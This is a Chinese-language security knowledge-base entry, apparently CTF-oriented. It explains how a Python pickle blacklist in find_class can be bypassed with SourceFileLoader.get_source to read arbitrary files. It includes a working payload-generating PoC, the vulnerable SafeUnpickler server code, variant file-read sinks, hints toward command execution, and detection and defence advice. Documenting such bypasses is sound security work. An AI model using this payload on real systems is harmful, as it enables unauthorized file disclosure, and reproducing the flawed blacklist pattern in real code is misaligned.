---
id: web-python-deserialization-pickle-blacklist-sourcefileloader-get-source-file-read
title: pickle 黑名单绕过：SourceFileLoader.get_source 作为任意文件读取 sink
type: scenario
domain: web
path: web/python/deserialization
technique: pickle-blacklist-sourcefileloader-get-source-file-read
tags:
- python
- pickle
- deserialization
- blacklist-bypass
- file-read
- importlib
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-13'
updated: '2026-12-13'
verification:
  verified_by: V1138
  verified_at: '2026-12-13T08:53:25+08:00'
  notes: 已对照原文核对黑名单内容与SourceFileLoader绕过并本地复现get_source读文件
url: /docs/web/python/deserialization/web-python-deserialization-pickle-blacklist-sourcefileloader-get-source-file-read/
draft: false
kb_aliases:
- _frozen_importlib_external.SourceFileLoader
- get_source 读文件
- SafeUnpickler 黑名单绕过
- pickle 文件读取
- importlib loader 滥用
---

## 一句话结论

当 `Unpickler.find_class` 用“完整点分名黑名单”拦截 `os.system`、`builtins.open`、`subprocess.*`、`__import__` 等危险对象时，黑名单外的标准库类 `_frozen_importlib_external.SourceFileLoader` 仍可被引用：用 `SourceFileLoader("x", "/flag").get_source("x")` 作为 `__reduce__` 的 callable，反序列化时会读取并返回 `/flag` 内容，实现不含 open/eval 的任意文件读取。

## 原理

- pickle 的 `GLOBAL` / `STACK_GLOBAL` 经 `find_class(module, name)` 解析对象；本例黑名单只判断 `f"{module}.{name}"` 是否等于列表中的字符串（`os.system`、`builtins.eval`、`pickle.loads` 等），不在列表中的组合一律放行——黑名单天然漏项。
- `SourceFileLoader` 是 importlib 的文件加载器：`SourceFileLoader(fullname, path)` 保存路径，`get_source(fullname)` 调 `get_data(path)` 读取该文件，再 `decode_source` 解码返回源码字符串；整个过程不需要 `open`、`__import__`、`eval` 这些被拦截的名字。
- `__reduce__` 返回 `(绑定方法, 参数元组)` 时 REDUCE 会以参数调用该绑定方法。pickle 序列化绑定方法 `obj.get_source` 的实际落点是 `builtins.getattr(obj, 'get_source')`（payload 中可见 `builtins.getattr`），而 `builtins.getattr` 不在黑名单里；loader 实例本身经其 `__reduce__` 以 `name`/`path` 字段重建。
- 服务端把结果 `list(result)` 打印或 JSON 化时，文件内容逐字符出现在响应里；即使只有异常回显，路径不存在/解码失败的差异也可用于探测。
- 本条只证明文件读取；要命令执行，可在黑名单外继续寻找带执行语义的类/函数（其他 loader、`pty`、`ctypes` 相关对象），思路相同。

## 触发条件

- 接口对用户可控数据调用 `pickle.loads` / `Unpickler.load`（示例为 base64 表单字段）。
- `find_class` 采用显式危险名黑名单（不是白名单），且未覆盖 `_frozen_importlib_external` / `importlib` 的加载器。
- 反序列化结果被回显（列表化、字符串化）或异常信息可见。
- 进程对目标文件有读权限，路径可预测。
- Python 3.5+（`_frozen_importlib_external` 模块名；公开别名为 `importlib.machinery.SourceFileLoader`），更老版本模块名不同。

## 利用步骤

1. 读源码确认 `find_class` 是黑名单还是白名单、匹配完整点分名还是模块/前缀。
2. 构造 `__reduce__`：返回 `(_frozen_importlib_external.SourceFileLoader("flag", "/flag").get_source, ("flag",))`。
3. `pickle.dumps` 后 base64 提交到入口。
4. 反序列化时 `get_source` 读取 `/flag`，结果随回显输出；换路径读取源码、配置等。
5. 黑名单若升级，尝试 `importlib.machinery.SourceFileLoader`、`importlib._bootstrap_external` 等等价模块路径，或其它未列出的 I/O 函数。

## PoC

```python
import pickle, base64, sys

class A(object):
    def __reduce__(self):
        return (sys.modules['_frozen_importlib_external']
                .SourceFileLoader("flag", "/flag").get_source, ("flag",))

print(base64.b64encode(pickle.dumps(A())).decode())
```

服务端等价逻辑：

```python
class SafeUnpickler(pickle.Unpickler):
    def find_class(self, module, name):
        if f"{module}.{name}" in BLACKLISTED_CLASSES:
            raise pickle.UnpicklingError("Forbidden class")
        return super().find_class(module, name)

result = SafeUnpickler(io.BytesIO(base64.b64decode(data))).load()
return f"Deserialized data: {list(result)}"   # 输出文件内容各字符
```

## 变体与关联

- 同思路 sink：`importlib.machinery.SourceFileLoader`、`importlib._bootstrap_external.SourceFileLoader`；`linecache.getline`、`fileinput`、`numpy.loadtxt` 等只要不在黑名单且能读文件即可。
- 黑名单工程问题：列表中的通配写法 `os.spawn*` 是字面量、匹配不到任何真实组合；`'builtins.compile' 'eval'` 因 Python 字符串字面量拼接实际等于 `builtins.compileeval`，属无效项——黑名单越长越容易漏。
- 关联：[[web-python-deserialization-pickle-blacklist-miss-subprocess-run-opcode]]（黑名单漏 subprocess，命令执行）；[[web-python-deserialization-restricted-unpickler-getattr-bypass]]（允许列表放行 getattr）；[[web-python-deserialization-restricted-unpickler-numpy-loadtxt-file-read]]（模块白名单内的文件读取 sink）。
- 边界：白名单式 `find_class`（只允许具体业务类）下不可用；结果不回显且无异常外带时只能盲读有限信息。

## 检测与防御

- 修复：不要反序列化不可信 pickle；必须使用时改为 `find_class` 白名单（仅业务 DTO 类），不要用黑名单。
- 防御：黑名单无论多长都可能漏（标准库 I/O 与加载器类极多）；对 pickle 数据做 HMAC 签名；反序列化放低权限子进程并限制文件系统。
- 检测：payload 中出现 `_frozen_importlib_external`、`SourceFileLoader`、`get_source`、`importlib` 等 GLOBAL 组合；反序列化回显中出现完整文件内容；对异常 `find_class` 尝试告警。
